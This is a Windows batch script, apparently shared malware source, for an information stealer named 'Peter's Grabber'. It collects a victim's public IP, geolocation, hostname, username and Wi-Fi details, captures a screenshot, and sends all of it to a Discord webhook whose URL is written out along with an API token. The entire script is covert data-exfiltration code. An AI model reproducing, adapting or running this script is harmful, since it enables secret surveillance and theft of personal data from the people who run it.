
@echo off 
chcp 65001
::SET WEBHOOK BELOW
::SET WEBHOOK BELOW
::SET WEBHOOK BELOW
https://discord.com/api/webhooks/1394431195961626697/RfV4-O_vPLPDCWhgf-koczOKjCog5QPu3udaCMudFTKZX7AeNe56U8rtzeaU-3yzXZJ1



set "api_url=https://api.ipify.org/"
for /f "delims=" %%i in ('curl %api_url%') do set "ip=%%i"
for /f "delims=" %%i in ('hostname') do set "pc_name=%%i"
netsh wlan show interfaces > wifi_info.txt
curl ipinfo.io/%ip%?token=7ac6b2bcbf4dae > ip_info.txt
set "json_content=@payload.json"
nircmd.exe cmdwait 200 savescreenshot "shot.png"
set attachment
(

echo {
echo   "content": "@everyone Peter's Grabber detect new hit!",
echo   "embeds": [
echo     {
echo       "title": "Informations",
echo       "description": "**IP Adress:**\n*```%ip%```* \n**PC Name:**\n *```%pc_name%```*\n**PC Username:**\n*```%username%```*\n**Discord Token:**\n*```This grabber dont steal token. i will add this option soon```*",
echo       "color": 14587632,
echo       "footer": {
echo         "text": "https://github.com/gole-nogi-wioslem/",
echo         "icon_url": "https://media.discordapp.net/attachments/1178476638091092119/1198343624480538715/download.webp?ex=65be8f78&is=65ac1a78&hm=d63304173c89b6465369e3e56cdfa09ad0bc22b0e757004840089fa71d45582e&=&format=webp&width=176&height=176"
echo       }
echo     }
echo   ],
echo   "username": "Peter's Grabber",
echo   "avatar_url": "https://media.discordapp.net/attachments/1178476638091092119/1198343624480538715/download.webp?ex=65be8f78&is=65ac1a78&hm=d63304173c89b6465369e3e56cdfa09ad0bc22b0e757004840089fa71d45582e&=&format=webp&width=176&height=176",
echo   "attachments": []
echo }

) > payload.json
curl -X POST -H "Content-Type: application/json" -d @payload.json %webhook%
curl -X POST -H "Content-Type: multipart/form-data" -F "file=@shot.png" -F "file2=@wifi_info.txt" -F "file3=@ip_info.txt" %webhook%





